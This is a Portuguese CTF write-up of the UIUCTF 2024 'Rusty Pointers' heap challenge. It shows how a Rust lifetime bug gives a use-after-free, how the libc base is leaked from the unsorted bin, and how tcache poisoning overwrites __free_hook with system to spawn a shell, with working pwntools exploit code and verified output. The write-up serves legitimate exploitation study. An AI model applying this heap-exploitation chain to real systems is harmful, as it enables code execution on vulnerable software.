# Rusty Pointers — Writeup

UIUCTF 2024 · pwn (heap/glibc) · Rust · glibc 2.31 (Ubuntu 20.04, sem safe-linking).

Exploit completo em `exploit.py`. Flag:
`uiuctf{who_knew_if_my_pointers_lived_forever_they_would_rust???}`.

## O programa

Menu de linha de comando:

- **1** cria uma Rule ou Note (64 bytes);
- **2** deleta, **3** lê, **4** edita (Rules ou Notes);
- **5** "Make a Law": aloca 2000 bytes e imprime os primeiros 16 bytes em hex;
- **6** sai.

Tipos relevantes (`main.rs:9-11`):

```rust
type RulesT = Vec<&'static mut [u8; LEN]>;   // LEN  = 64
type NotesT = Vec<Box<[u8; LEN]>>;
type LawsT  = Vec<Box<[u8; LEN3]>>;          // LEN3 = 80, não usado
```

`Box` usa o alocador do sistema, então Rules e Notes são `malloc(64)` /
`free(64)`; a Law de 2000 bytes é `malloc(2000)` / `free(2000)`.
Mitigações do binário: PIE, NX, Full RELRO, sem canary — nada disso importa
aqui, o alvo é o heap.

## A vulnerabilidade

`get_ptr` (`main.rs:83`) "lava" um lifetime e devolve `&'static mut`:

```rust
const S: &&() = &&();
fn get_ptr<'a, 'b, T: ?Sized>(x: &'a mut T) -> &'b mut T {
    fn ident<'a, 'b, T: ?Sized>(_: &'a &'b (), v: &'b mut T) -> &'a mut T { v }
    let f: fn(_, &'a mut T) -> &'b mut T = ident;
    f(S, x)
}
```

`get_rule` (`main.rs:64-67`) e `get_law` (`main.rs:70-74`) fazem
`Box::new(...)`, passam o `Box` por `get_ptr` e retornam a referência. O
`Box` é liberado no `return`, mas o compilador acha que a referência é
`'static` (o truque força a inferência de tipo a aceitar `'a = 'static`). O
resultado é use-after-free com escrita: `rules` guarda handles para chunks
**já liberados**.

É a falha antiga de lifetime (rust-lang/rust#25860). O binário foi compilado
com rustc 1.75.0 (visível no DWARF); rustc atual (1.100) rejeita esse código
com "lifetime may not live long enough", por isso não dá para recompilar —
o binário distribuído é a fonte da verdade.

## Alocador: chunks, tcache e bins

`malloc(n)` devolve um *chunk* com header de 16 bytes (`prev_size`, `size`) e
o total arredondado para múltiplo de 16:

`chunk = align16(n + 8)` (arredondado para cima, múltiplo de 16)

| Alocação | request | chunk | forced into |
|---|---|---|---|
| Rule / Note (`Box<[u8; 64]>`) | 64 | `0x50` | tcache |
| buffer da Law | 2000 | `0x7e0` | unsorted bin |
| `_buffer2` (16 bytes) | 16 | `0x20` | tcache |

O ponteiro devolvido é `chunk + 0x10`, alinhado em 16. Ou seja, os primeiros
16 bytes do buffer **são** a metadata da lista quando o chunk está livre —
fonte do leak e do write.

- **tcache**: 64 buckets por tamanho, até 7 chunks cada, só para chunk ≤
  `0x410`. Push/pop LIFO, por tamanho exato, sem consolidação. Metadata:
  `user[0..8] = next`, `user[8..16] = key` (detecção de double-free).
- **unsorted bin**: lista duplamente ligada dentro de `main_arena` (libc).
  Chunks grandes (ou tcache cheia) vão para cá; `user[0..8] = fd`,
  `user[8..16] = bk`. `malloc` varre esse bin e usa match exato ou ordena
  para small/large bins.

É a classe de tamanho que decide se um chunk livre contém ponteiro de heap
(tcache) ou de libc (unsorted).

## O leak da Law (e por que ela aloca dois buffers)

```rust
let bufa = Box::new([b'\0'; LEN2]);    // 2000 = 0x7e0
let _bufb = Box::new([b'\0'; LEN2]);
std::mem::drop(bufa);                   // free: buffer está na unsorted
let buf: &mut [u8; 2000] = get_law();  // dangling ref
```

Layout confirmado no gdb (breakpoint em `main.rs:127`):

```
bufa  = 0x5555555c6b00
_bufb = 0x5555555c72e0   (= bufa + 0x7e0, adjacente acima)
buf   = 0x5555555c6b00   (get_law reutilizou bufa)
buf[0..16] = 0x7ffff7f7cbe0, 0x7ffff7f7cbe0
```

1. `free(bufa)` vai para a unsorted bin (0x7e0 > 0x410).
2. `_bufb` é a **cerca**: se `bufa` fosse adjacente ao top chunk, o `free`
   fundiria com o top e não escreveria `fd`/`bk`. `bufb` impede isso.
3. `get_law` pede `malloc(2000)`; existe um chunk `0x7e0` exato na unsorted,
   então o alocador devolve o endereço de `bufa`. No `return`, o `Box` é
   liberado de novo — desta vez com `bufb` vivo acima, então sem fusão — e o
   `free` grava `fd = bk = &main_arena.bins[0]`.
4. `make_law` lê esses 16 bytes pela referência pendurada e imprime os dois
   valores (iguais, pois o chunk está sozinho na lista).

O `_buffer2` de 16 bytes é inerte neste caminho: como `buf` reutiliza `bufa`,
ele foi parar no top, não ao lado do chunk do leak.

`main_arena` fica na libc, a um offset fixo `0x1ecbe0` da base. ASLR muda a
base, não a diferença:

`libc base = leak - 0x1ecbe0`

Conferência: `(leak - 0x1ecbe0) & 0xfff == 0` e o leak sempre termina em
`0xbe0`.

**Por que precisamos do leak:** os alvos são endereços absolutos —
`__free_hook` (onde escrever) e `system` (o que escrever). PIE/ASLR randomizam
a libc a cada execução; sem a base não temos como montar esses endereços. Não
é preciso leak de heap: na glibc 2.31 o `next` da tcache é ponteiro cru (sem
safe-linking), e o próprio handle da Rule já aponta para o chunk certo.

## Primitivas

1. **UAF / overlap**: uma Rule guarda `&'static mut` para um chunk `0x50`
   liberado. A próxima alocação de `0x50` (uma Note) reaproveita exatamente
   esse chunk; escrever pela Rule altera o objeto que a Note possui.
2. **Tcache poisoning**: com o chunk na tcache, os primeiros 8 bytes do buffer
   são o `next`. Escrever `p64(__free_hook)` pela Rule faz a próxima
   `malloc(0x50)` devolver `__free_hook`.

**Por que duas Notes:** `tcache_get` decrementa um contador e, ao chegar a
zero, para de consultar o bucket. Com uma única entrada, depois de popar o
chunk real o contador zera e o segundo `malloc` ignoraria o ponteiro
envenenado (iria para o top). Com duas:

| passo | tcache 0x50 (count) | efeito |
|---|---|---|
| 2 Notes, deletar as duas | `B -> A` (2) | duas entradas livres |
| criar Rule | `B -> A` (2) | `malloc` popa B, `Box` libera B de novo; `rules[0]` aponta B |
| editar Rule com `__free_hook` | `B -> __free_hook` (2) | sobrescreve `next` de B |
| criar Note #1 | `__free_hook` (1) | popa B (chunk real, guardará `/bin/sh`) |
| criar Note #2 | vazio (0) | popa o chunk falso em `__free_hook` |

A Note #1 e a #2 têm papéis diferentes: #1 é o buffer cujo `free` dispara o
hook, então precisa conter `"/bin/sh"`; #2 é o handle de escrita em
`__free_hook`, onde colocamos `system`.

## Cadeia

| # | Ação | Efeito |
|---|---|---|
| 1 | Law | leak de libc; `base = leak - 0x1ecbe0` |
| 2 | 2 Notes, deletar as duas | tcache `B -> A`, count 2 |
| 3 | Criar Rule | `rules[0]` pendurado em B (`B` livre) |
| 4 | Editar Rule 0 com `__free_hook` | `B.next = __free_hook` |
| 5 | Criar 2 Notes | `notes[0] = B`, `notes[1] = &__free_hook` |
| 6 | `notes[0] = "/bin/sh"`, `notes[1] = system` | `__free_hook = system` |
| 7 | Deletar Note 0 | `free(B)` → `system("/bin/sh")` |

A ordem é obrigatória: tcache é LIFO e de tamanho exato; qualquer
alocação/liberação de `0x50` no meio muda quem cai onde.

Núcleo do exploit (versão completa em `exploit.py`):

```python
leak = chal.make_law()
libc.address = leak - ARENA_OFFSET
free_hook = libc.symbols["__free_hook"]
system = libc.symbols["system"]

chal.make_note(); chal.make_note()
chal.del_note(0); chal.del_note(0)      # tcache: B -> A (count 2)
chal.make_rule()                        # popa B, libera B, rules[0] -> B
chal.ed_rule(0, p64(free_hook))         # B.next = __free_hook
chal.make_note(); chal.make_note()      # notes[0]=B, notes[1]=__free_hook
chal.ed_note(0, b"/bin/sh\x00")
chal.ed_note(1, p64(system))            # __free_hook = system
chal.del_note(0)                        # free(B) -> system("/bin/sh")
```

## Offset da libc (medido, não copiado)

Roda-se o binário local uma vez, captura-se o leak e a base real da libc via
`/proc/<pid>/maps` (`p.libs()` do pwntools):

```python
import os
from pwn import process

ROOT = os.path.dirname(os.path.abspath(__file__))
p = process([
    os.path.join(ROOT, "dist/lib/ld-linux-x86-64.so.2"),
    "--library-path", os.path.join(ROOT, "dist/lib"),
    os.path.join(ROOT, "dist/rusty_ptrs"),
], cwd=ROOT)
p.recvuntil(b"> "); p.sendline(b"5")
leak = int(p.recvline().split(b",")[0], 16)
base = [b for k, b in p.libs().items() if "libc" in k][0]
print(hex(leak - base))          # 0x1ecbe0
```

ASLR muda a base, não a diferença (execuções distintas dão o mesmo offset).
Símbolos do `dist/libc-2.31.so`: `system` = `0x52290`, `__free_hook` =
`0x1eee48` (lidos do ELF em tempo de execução pelo exploit).

## Execução

```bash
python3 exploit.py                                  # local
python3 exploit.py --gdb                            # depuração
python3 exploit.py --remote rustyptrs.chal.uiuc.tf  # TLS
```

Saída local verificada:

```
[*] leak:      0x7f6c3fd6bbe0
[*] libc base: 0x7f6c3fb7f000
[*] free_hook: 0x7f6c3fd6de48
[*] system:    0x7f6c3fbd1290
uiuctf{who_knew_if_my_pointers_lived_forever_they_would_rust???}
```

O exploit usa caminhos **relativos ao próprio script** e roda com `cwd = ROOT`.
`dist/` mantém os arquivos oficiais sem alteração (o `rusty_ptrs` é
byte-idêntico ao do `dist.zip`). Na primeira execução local, o exploit gera
`build/rusty_ptrs` (ignorado pelo git) reescrevendo dois campos do ELF no
lugar, sem `patchelf`: `PT_INTERP` vira `dist/lib/ld.so` (symlink relativo para
o loader 2.31) e `DT_RUNPATH` vira `$ORIGIN/../dist/lib`, usando slots
`DT_NULL` livres de `.dynamic`. `dist/lib/` contém symlinks de SONAME
(`libc.so.6`, `libpthread.so.0`, `libgcc_s.so.1`, `ld-linux-x86-64.so.2`,
`ld.so`) e um stub de `libdl.so.2` (o binário tem NEEDED mas não importa nenhum
símbolo `dl*`). A cópia só roda com o diretório atual na raiz do writeup, por
causa do interpreter relativo; `RUNPATH` é por binário, então processos filhos
(o `/bin/sh` do `system()`) continuam usando a glibc do sistema. `flag.txt`
fica na raiz para o `cat flag.txt` local.

Requer `pwntools` (`requirements.txt`). `--gdb` precisa de emulador de
terminal (`TERMINAL='tmux splitw -h' python3 exploit.py --gdb`).

## Container (fidelidade)

`Dockerfile` mínimo: base `ubuntu:20.04` fixada por digest
(`sha256:8feb4d8ca5354def3d8fce243717141ce31e2c428701f6682bd2fafe15388214`),
usada só para `socat`, `/bin/sh` e `useradd`; sem nsjail/PoW. O processo do
desafio roda com a glibc 2.31 distribuída: `run.sh` (EXEC do socat) executa
`glibc/ld-linux-x86-64.so.2 --library-path glibc rusty_ptrs`, com
`libc-2.31.so`, `ld-2.31.so`, `libpthread-2.31.so`, `libgcc_s.so.1` e o stub
`libdl.so.2` copiados de `dist/`.

```bash
docker build -t rusty-pointers:local .
docker run --rm -p 127.0.0.1:1337:1337 rusty-pointers:local
python3 exploit.py --remote 127.0.0.1 --no-ssl
```

O container usa o binário original de `dist/` (sem patch) e a `libc-2.31.so`
distribuída (byte-idêntica, sha256 `46dcc397...`), independente da libc da
imagem base. Verificado contra o container:
leak, base e símbolos (`system` = `0x52290`, `__free_hook` = `0x1eee48`,
`main_arena.bins[0]` = `0x1ecbe0`) batem com o `libc-2.31.so` distribuído.

Limitações: o Dockerfile oficial (base kctf) não é reproduzível localmente
sem o cluster kCTF, PoW e `--privileged` — este container basta para testar o
exploit.

## Referências

- rust-lang/rust#25860 — lifetime unsoundness usada por `get_ptr`.
- Código-fonte do desafio: `dist/main.rs`.
